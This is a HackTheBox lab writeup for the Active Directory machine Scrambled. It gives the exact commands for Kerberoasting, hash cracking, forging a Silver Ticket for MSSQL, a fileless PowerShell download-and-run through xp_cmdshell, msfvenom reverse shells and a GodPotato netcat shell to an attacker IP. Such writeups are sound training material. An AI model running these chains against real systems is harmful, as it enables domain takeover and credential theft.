---
title: HackTheBox | Scrambled
description: Writeup of the medium-rated Windows Active Directory machine Scrambled from HackTheBox, a Kerberos-only box featuring a Silver Ticket attack against MSSQL and a GodPotato SYSTEM escalation.
date: 2025-10-25 12:00:00 +0100
categories: [Active Directory, Machines]
tags: [Active Directory, HackTheBox, Windows, Kerberos, NTLM disabled, Kerberoasting, Silver Ticket, MSSQL, xp_cmdshell, SeImpersonatePrivilege, GodPotato, impacket, ticketer]
image:
  path: /assets/img/ad-scrambled/scrambled.webp?v=2
---

<div class="writeup medium" markdown="1">

> **Scrambled** is a medium-rated Windows Active Directory machine on HackTheBox where NTLM is disabled domain-wide, so every authentication step runs over Kerberos. The intranet leaks a valid username and a password-reset quirk that gives me a foothold account. From there it is Kerberoasting to `sqlsvc`, and because I own that service account's password I forge a **Silver Ticket** to log into MSSQL as admin without ever touching the KDC. The database hands over another account, `xp_cmdshell` gives a shell, and `SeImpersonatePrivilege` plus GodPotato finishes the box as SYSTEM.
{: .prompt-info }

<div class="wu-meta" markdown="0">
  <div><span class="k">Target</span><span class="v">DC1.scrm.local</span></div>
  <div><span class="k">OS</span><span class="v">Windows Server 2019</span></div>
  <div><span class="k">Difficulty</span><span class="v">Medium</span></div>
  <div><span class="k">Domain</span><span class="v">scrm.local (NTLM disabled)</span></div>
  <div><span class="k">Key path</span><span class="v">Kerberoast → Silver Ticket (MSSQL) → GodPotato</span></div>
</div>

## Reconnaissance

### Port scan

A full port sweep, then service detection:

```bash
$ nmap -p- -T4 10.10.11.168
$ nmap -p53,80,88,135,139,389,445,464,593,3269,5985,9389 -sC -sV -T4 -oN nmap.txt 10.10.11.168

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0  (Scramble Corp Intranet)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: scrm.local)
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019
3268/tcp  open  ldap
4411/tcp  open  found?        SCRAMBLECORP_ORDERS_V1.0.3;
5985/tcp  open  http          (WinRM)
9389/tcp  open  mc-nmf        .NET Message Framing
```

A domain controller for `scrm.local` (`DC1.scrm.local`), with IIS, MSSQL on 1433, and a custom "SCRAMBLECORP_ORDERS" service on 4411. The LDAP certificate confirms the DC hostname.

### HTTP: the Scramble Corp intranet

The site on port 80 is a corporate intranet. The `support.html` page offers account functions like password reset and account creation:

![Support page](/assets/img/ad-scrambled/01-support-page.webp)
_The intranet support page._

A note on the same page confirms what the Kerberos-heavy scan already suggested: **NTLM authentication is disabled** on the network, so only Kerberos is supported.

![NTLM disabled note](/assets/img/ad-scrambled/02-ntlm-disabled-note.webp)
_NTLM is off; Kerberos only._

`/supportrequest.html` leaks a support email and a username, `ksimpson`, which I confirmed as valid with `kerbrute`:

![supportrequest leaks ksimpson](/assets/img/ad-scrambled/03-supportrequest-ksimpson.webp)
_A valid username, `ksimpson`._

`/salesorders.html` discloses the DC hostname `dc1.scrm.local` and mentions a log file named `ScrambleDebugLog` worth looking at after a foothold:

![salesorders discloses the DC hostname](/assets/img/ad-scrambled/04-salesorders-dc-hostname.webp)
_DC hostname and a reference to a debug log._

The important one is `/passwords.html`: the self-service reset via the web app is not working yet, but a user can request a reset by message, and the new password is set to the same value as the username.

![passwords page](/assets/img/ad-scrambled/05-passwords-page.webp)
_Reset passwords are set equal to the username._

So the plan is simple: with a valid username, try the username as the password.

### LDAP and SMB

LDAP needs valid credentials, anonymous binds get nothing:

![LDAP needs credentials](/assets/img/ad-scrambled/06-ldap-needs-creds.webp)
_No anonymous LDAP._

SMB has signing required and no null sessions, but testing `ksimpson:ksimpson` over Kerberos works (after a few retries while the clock settled):

```bash
$ netexec smb dc1.scrm.local -u 'ksimpson' -p 'ksimpson' --kerberos -d scrm.local --shares
```

![ksimpson authenticates to SMB](/assets/img/ad-scrambled/07-ksimpson-smb.webp)
_`ksimpson:ksimpson` is valid; READ on IPC$, NETLOGON, Public, SYSVOL._

### Public share

Accessing `Public` over Kerberos with impacket's smbclient:

```bash
$ impacket-smbclient -k -dc-ip 10.10.11.168 scrm.local/ksimpson:ksimpson@dc1.scrm.local
# shares  ->  use Public  ->  ls  ->  mget *
```

![Public share contents](/assets/img/ad-scrambled/08-public-share.webp)
_Selecting the share and pulling everything down._

## Kerberoasting to sqlsvc

Now that I have a valid account, I checked for Kerberoastable users. Running `impacket-GetUserSPNs` throws `CCACHE File not found` at first, but the tool requests a TGT for `ksimpson` on its own and uses it:

```bash
$ impacket-GetUserSPNs -k -dc-ip 10.10.11.168 -dc-host dc1.scrm.local scrm.local/ksimpson:ksimpson
```

![GetUserSPNs finds sqlsvc](/assets/img/ad-scrambled/09-getuserspns-sqlsvc.webp)
_The `MSSQLSvc` SPN is registered to `sqlsvc`._

The cleaner way is to request the TGT myself, inject it, and reuse it:

```bash
$ impacket-getTGT -k -dc-ip 10.10.11.168 scrm.local/ksimpson:ksimpson
$ export KRB5CCNAME=ksimpson.ccache
$ impacket-GetUserSPNs -k -no-pass -dc-ip 10.10.11.168 -dc-host dc1.scrm.local scrm.local/ksimpson
```

![getTGT for ksimpson](/assets/img/ad-scrambled/10-gettgt-ksimpson.webp)
_Requesting a TGT up front._

![Kerberoastable enumeration](/assets/img/ad-scrambled/11-kerberoast-enum.webp)
_`sqlsvc` is the Kerberoastable account._

### Request and crack the service ticket

```bash
$ impacket-GetUserSPNs -k -no-pass -dc-ip 10.10.11.168 -dc-host dc1.scrm.local -request-user sqlsvc -outputfile sqlsvc_tgs scrm.local/ksimpson
```

![Requesting the sqlsvc ticket](/assets/img/ad-scrambled/12-request-st-1.webp)
_Requesting `sqlsvc`'s service ticket._

![Service ticket saved](/assets/img/ad-scrambled/13-request-st-2.webp)
_The TGS saved to a file._

```bash
$ hashcat -m 13100 --force -a 0 sqlsvc_tgs /usr/share/wordlists/rockyou.txt
...:Pegasus60
```

- **Username:** `sqlsvc`
- **Password:** `Pegasus60`

Testing the credentials:

```bash
$ netexec smb dc1.scrm.local -k -d scrm.local -u 'sqlsvc' -p 'Pegasus60'
```

![Validating sqlsvc](/assets/img/ad-scrambled/14-test-sqlsvc.webp)
_`sqlsvc` credentials confirmed._

## Foothold: Silver Ticket into MSSQL

### First attempt (standard Kerberos login)

The natural move is to authenticate to MSSQL with `sqlsvc` over Kerberos. I requested a TGT, then a service ticket for `MSSQLSvc`, and pointed `impacket-mssqlclient` at it:

```bash
$ impacket-getTGT -dc-ip 10.10.11.168 scrm.local/sqlsvc:Pegasus60
```

![getTGT for sqlsvc](/assets/img/ad-scrambled/15-gettgt-sqlsvc.webp)
_A TGT for `sqlsvc`._

```bash
$ KRB5CCNAME=sqlsvc_tgt.ccache
$ impacket-getST -spn MSSQLSvc/dc1.scrm.local -k -no-pass -dc-ip 10.10.11.168 scrm.local/sqlsvc
```

![getST for MSSQLSvc](/assets/img/ad-scrambled/16-getst-mssql.webp)
_Requesting the MSSQL service ticket._

```bash
$ impacket-mssqlclient -k -no-pass -dc-ip 10.10.11.168 scrm.local/sqlsvc@dc1.scrm.local
```

But the login fails for `SCRM\sqlsvc`:

![MSSQL login fails](/assets/img/ad-scrambled/17-mssql-fail.webp)
_A normal login does not get in._

### Silver Ticket attack

Since I have the password (and therefore the NT hash) of the account running the MSSQL service, I can forge my own service ticket with a PAC that claims administrative rights on that service. That is a **Silver Ticket**: it is signed with the service account's key, so the KDC is never involved and the service trusts it.

I need three ingredients.

**1. The domain SID.** I pulled it from the PAC with `impacket-getPac`:

```bash
$ impacket-getPac -targetUser 'ksimpson' scrm.local/'ksimpson':'ksimpson'
```

![getPac for the domain SID](/assets/img/ad-scrambled/18-getpac-sid.webp)
_Recovering the domain SID from the PAC._

**2. The NT hash of `sqlsvc`.** I have the plaintext, so I converted it to an NT hash:

![NTLM hash of the password](/assets/img/ad-scrambled/19-ntlm-hash-gen.webp)
_The NT hash for `Pegasus60`._

**3. Forge the ticket** with `impacket-ticketer`, impersonating an arbitrary user (`razer`) for the `MSSQLSvc` SPN:

```bash
$ impacket-ticketer -spn MSSQLSvc/dc1.scrm.local -nthash b999a16500b87d17ec7f2e2a68778f05 -domain scrm.local -domain-sid S-1-5-21-2743207045-1827831105-2542523200 razer
```

![Forging the Silver Ticket](/assets/img/ad-scrambled/20-ticketer-forge.webp)
_The forged MSSQL service ticket._

Loading the ticket and connecting grants admin access to MSSQL:

```bash
$ export KRB5CCNAME=razer.ccache
$ impacket-mssqlclient -k -no-pass -dc-ip 10.10.11.168 scrm.local/razer@dc1.scrm.local
```

![MSSQL access via the Silver Ticket](/assets/img/ad-scrambled/21-mssql-silver-access.webp)
_Admin on the MSSQL service as the forged `razer`._

### Mining the ScrambleHR database

```sql
> enum_db
> use ScrambleHR;
> SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE = 'BASE TABLE';
> SELECT * FROM UserImport
```

![ScrambleHR UserImport table](/assets/img/ad-scrambled/22-scramblehr-userimport.webp)
_A stored credential in the `UserImport` table._

- **Username:** `MiscSvc`
- **Password:** `ScrambledEggs9900`

Testing it, SMB works but WinRM returns odd errors:

```bash
$ netexec smb   dc1.scrm.local -k -d scrm.local -u 'MiscSvc' -p 'ScrambledEggs9900'
$ netexec winrm dc1.scrm.local -k -d scrm.local -u 'MiscSvc' -p 'ScrambledEggs9900'
```

![Testing MiscSvc](/assets/img/ad-scrambled/23-test-miscsvc.webp)
_`MiscSvc` works on SMB._

### xp_cmdshell and a shell

`xp_cmdshell` is disabled, but as admin on the MSSQL instance I can turn it on:

```sql
> enable_xp_cmdshell
> xp_cmdshell whoami
```

![Enabling xp_cmdshell](/assets/img/ad-scrambled/24-enable-xpcmdshell.webp)
_Command execution through the database._

I hosted `Invoke-PowerShellTcp.ps1` from nishang on an HTTP server, started a netcat listener, and executed a fileless download-and-run:

```sql
EXEC xp_cmdshell 'echo IEX(New-Object Net.WebClient).DownloadString("http://10.10.14.22/Invoke-PowerShellTcp.ps1") | powershell -noprofile'
```

![Reverse shell as sqlsvc](/assets/img/ad-scrambled/25-shell-sqlsvc.webp)
_A shell running as `sqlsvc`._

For a more stable session I generated a meterpreter payload, uploaded and ran it against a multi/handler:

```bash
$ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.22 LPORT=9998 -f exe -o revshell.exe
$ msfconsole -q -x "use multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set lhost 10.10.14.22; set lport 9998; exploit"
```

![Meterpreter session](/assets/img/ad-scrambled/26-meterpreter.webp)
_A stable meterpreter session._

## Privilege Escalation to SYSTEM

### SeImpersonatePrivilege

As `sqlsvc` on the DC I hold `SeImpersonatePrivilege`, the classic potato escalation primitive:

![SeImpersonatePrivilege present](/assets/img/ad-scrambled/27-seimpersonate-priv.webp)
_`sqlsvc` has `SeImpersonatePrivilege`._

My first token-abuse attempt failed:

![First impersonation attempt fails](/assets/img/ad-scrambled/28-juicypotato-fail.webp)
_The initial attempt did not return a SYSTEM shell._

### GodPotato

GodPotato works across the newer Windows and .NET versions where the older potatoes fall short. Abusing the same privilege:

```powershell
PS> .\GodPotato.exe -cmd "C:\Temp\nc64.exe 10.10.14.22 9994 -e cmd.exe"
```

![GodPotato returns SYSTEM](/assets/img/ad-scrambled/29-godpotato-system.webp)
_A SYSTEM shell on DC1._

## Attack chain

From the intranet to SYSTEM on the DC:

1. Enumerated the intranet, confirmed NTLM is disabled (Kerberos only), and recovered the valid username `ksimpson`.
2. Used the password-reset quirk (`ksimpson:ksimpson`) to authenticate over Kerberos and read the `Public` share.
3. Kerberoasted `sqlsvc` and cracked the ticket to `Pegasus60`.
4. Forged a Silver Ticket for `MSSQLSvc` with the `sqlsvc` hash and logged into MSSQL as admin.
5. Read `MiscSvc:ScrambledEggs9900` from the `ScrambleHR` database, enabled `xp_cmdshell`, and caught a shell as `sqlsvc`.
6. Abused `SeImpersonatePrivilege` with GodPotato to escalate to SYSTEM.

![Scrambled attack path from recon to SYSTEM](/assets/img/ad-scrambled/scrambled-attack-chain.svg)
_The full path, from the intranet foothold to SYSTEM on DC1._

## Key takeaways

What this box is really teaching:

- Disabling NTLM changes your tooling, not your odds. Every step goes through Kerberos: `getTGT`, `KRB5CCNAME`, and `-k` on impacket and netexec.
- Predictable reset policies are credentials. "New password equals the username" plus one leaked, valid username is a foothold.
- A Silver Ticket needs no KDC. With the service account's hash, the domain SID and the SPN, `ticketer` forges a ticket the MSSQL service accepts, so a failed interactive login is no obstacle.
- Databases hold more than data. `xp_cmdshell` turns MSSQL admin into code execution, and stored tables leaked a second account.
- `SeImpersonatePrivilege` on a service account leads straight to SYSTEM, and when an older potato fails, GodPotato covers the modern Windows and .NET versions.

</div>
